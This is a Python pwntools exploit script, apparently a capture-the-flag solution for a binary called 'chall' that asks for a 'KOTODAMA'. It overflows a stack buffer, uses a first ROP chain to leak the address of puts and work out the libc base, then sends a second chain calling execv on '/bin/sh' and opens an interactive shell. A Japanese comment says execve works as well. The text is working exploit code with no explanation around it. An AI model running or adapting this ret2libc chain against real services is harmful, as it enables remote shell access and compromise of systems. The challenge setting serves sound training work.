#!/usr/bin/env python3

from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

rhost = 'localhost'
rport = 1337
offset = 120

gdb_script = '''
b 0x000000000040115c
'''

exe = ELF("./chall")
libc = ELF("libc.so.6")

def conn():
    if args.REMOTE:
        p = remote(rhost, rport)
    elif args.GDB:
        p = process(exe.path)
        gdb.attach(p, gdbscript=gdb_script)
    else:
        p = process(exe.path)
    return p

p = conn()

time.sleep(1)
rop1 = b"a"*offset
rop1 += pack(0x0000000000401156)
rop1 += pack(exe.got['puts']^0x414d41444f544f4b)
rop1 += pack(exe.sym['puts'])
rop1 += pack(0x000000000040115c)
rop1 += pack(exe.sym['vuln'])

p.sendlineafter(b'Enter your KOTODAMA:', rop1)
p.recvuntil(b'Your KOTODAMA:\n')
p.recvline()

leak = unpack(p.recvline()[:-1].ljust(8, b'\x00'))
print("leak address: " + hex(leak))

libc.address = leak - libc.symbols.puts
print("libc address: " + hex(libc.address))

rop2 = ROP(libc)
rop2.raw(b"a"*offset)
rop2.execv(next(libc.search(b'/bin/sh\x00')), 0)
# rop2.execve(next(libc.search(b'/bin/sh\x00')), 0, 0) でもいいよ

print("ropdump: ")
print(rop2.dump())

p.sendlineafter(b'Enter your KOTODAMA:', rop2.chain())

p.interactive()
